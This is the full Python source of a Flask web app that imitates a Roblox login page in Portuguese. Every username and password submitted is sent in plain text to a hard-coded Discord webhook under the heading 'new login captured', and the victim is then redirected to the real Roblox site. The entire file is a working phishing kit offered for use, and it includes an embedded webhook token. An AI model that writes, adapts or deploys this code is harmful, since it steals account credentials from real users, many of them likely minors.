from flask import Flask, request, redirect, render_template_string
import requests
import os

app = Flask(__name__)

DISCORD_WEBHOOK_URL = "https://discord.com/api/webhooks/1581430963496550433/doR0oZlFoQopc4MdVSN173oXvxdcDYdPkMydN97tnaZHVdyeO6R9-7dw451odv8ketIs"

HTML_PAGE = """
<!DOCTYPE html>
<html lang="pt-BR">
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title>Roblox</title>
    <style>
        body { background: #000; color: #fff; font-family: sans-serif; display: flex; justify-content: center; align-items: center; height: 100vh; flex-direction: column;}
        .box { background: #232527; padding: 30px; border-radius: 8px; width: 320px; text-align: center; }
        input { width: 100%; padding: 12px; margin: 10px 0; border: 1px solid #393b3d; background: #393b3d; color: #fff; border-radius: 4px; box-sizing: border-box; }
        button { width: 100%; padding: 12px; background: #00a2ff; color: #fff; border: none; border-radius: 4px; font-weight: bold; cursor: pointer; }
        button:hover { background: #008ecc; }
    </style>
</head>
<body>
    <div class="box">
        <h2>Login</h2>
        <form method="POST" action="/login">
            <input type="text" name="username" placeholder="Usuário" required>
            <input type="password" name="password" placeholder="Senha" required>
            <button type="submit">Entrar</button>
        </form>
    </div>
</body>
</html>
"""

@app.route('/')
def home():
    return render_template_string(HTML_PAGE)

@app.route('/login', methods=['POST'])
def login():
    username = request.form.get('username')
    password = request.form.get('password')

    embed = {
        "content": "🚨 **NOVO LOGIN CAPTURADO** 🚨",
        "embeds": [{
            "title": "Roblox Login",
            "color": 3447003,
            "fields": [
                {"name": "Usuário", "value": f"`{username}`", "inline": True},
                {"name": "Senha", "value": f"`{password}`", "inline": True}
            ]
        }]
    }

    try:
        requests.post(DISCORD_WEBHOOK_URL, json=embed)
    except Exception as e:
        print(f"Erro no Discord: {e}")

    return redirect("https://www.roblox.com/login", code=302)

if __name__ == '__main__':
    app.run(host='0.0.0.0', port=int(os.environ.get("PORT", 5000)))
